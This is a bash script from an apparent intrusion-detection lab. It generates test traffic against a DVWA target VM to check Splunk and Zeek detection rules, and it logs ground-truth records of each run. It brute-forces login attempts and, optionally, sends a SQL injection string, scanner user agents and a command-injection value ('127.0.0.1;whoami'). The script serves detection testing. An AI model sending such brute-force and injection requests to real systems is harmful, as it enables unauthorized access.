#!/usr/bin/env bash
# Attack script: Basic - HTTP Brute Force + Web Signature Test (run on VM1 Kali)
# Triggers:
#   - detections/basic-attack-rules/http-brute-force.spl
#   - (optional --with-sig) zeek/signatures/tool-ua.sig & webapp-exploit.sig
#
# Usage:
#   bash attacks/basic/run_http_bruteforce.sh [--target IP] [--attempts N] [--with-sig] [--gt-file PATH]
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "$SCRIPT_DIR/../.." && pwd)"
# shellcheck source=../../lab/common.sh
source "$REPO_ROOT/lab/common.sh"
load_env

TARGET="$VM3_IP"
ATTEMPTS=15
WITH_SIG=0
GT_FILE="${GROUND_TRUTH_LOG:-/tmp/idps_ground_truth.jsonl}"

while [[ $# -gt 0 ]]; do
  case "$1" in
    --target) TARGET="${2:-$VM3_IP}"; shift 2 ;;
    --attempts) ATTEMPTS="${2:-15}"; shift 2 ;;
    --with-sig) WITH_SIG=1; shift ;;
    --gt-file) GT_FILE="${2:-$GT_FILE}"; shift 2 ;;
    -h|--help)
      echo "Usage: $0 [--target IP] [--attempts N] [--with-sig] [--gt-file PATH]"
      exit 0 ;;
    *) die "Unknown argument: $1" ;;
  esac
done

EPISODE_ID="ep-basic-httpbrute-$(date -u +%Y%m%dT%H%M%SZ)-$$"
START_TIME="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
log "[Basic HTTP Brute Force] episode=$EPISODE_ID src=$VM1_IP target=$TARGET attempts=$ATTEMPTS"

for ((i = 1; i <= ATTEMPTS; i++)); do
  curl -s -m 3 -X POST "http://${TARGET}/dvwa/login.php" \
    -d "username=admin&password=wrongpass${i}&Login=Login" >/dev/null || true
  # Also trigger 401/403 probe on restricted path
  curl -s -m 3 -u "admin:wrongpass${i}" "http://${TARGET}/server-status" >/dev/null || true
done

if [[ "$WITH_SIG" -eq 1 ]]; then
  log "[Basic + Zeek Sig] sending scanner User-Agent and CMDi/SQLi test payloads"
  curl -s -m 3 -A "sqlmap/1.7.11#stable (https://sqlmap.org)" "http://${TARGET}/dvwa/?id=1%27+OR+1%3D1--" >/dev/null || true
  curl -s -m 3 -A "Nikto/2.5.0" "http://${TARGET}/dvwa/" >/dev/null || true
  curl -s -m 3 -X POST "http://${TARGET}/dvwa/vulnerabilities/exec/" \
    -d "ip=127.0.0.1;whoami&Submit=Submit" >/dev/null || true
fi

END_TIME="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
printf '{"episode_id":"%s","uc":"basic","start_time":"%s","end_time":"%s","src_host":"%s","dest_host":"%s","action":"http_brute_force_%s_attempts"}\n' \
  "$EPISODE_ID" "$START_TIME" "$END_TIME" "$VM1_IP" "$TARGET" "$ATTEMPTS" >> "$GT_FILE"
log "[Basic HTTP Brute Force] done; ground_truth appended to $GT_FILE"
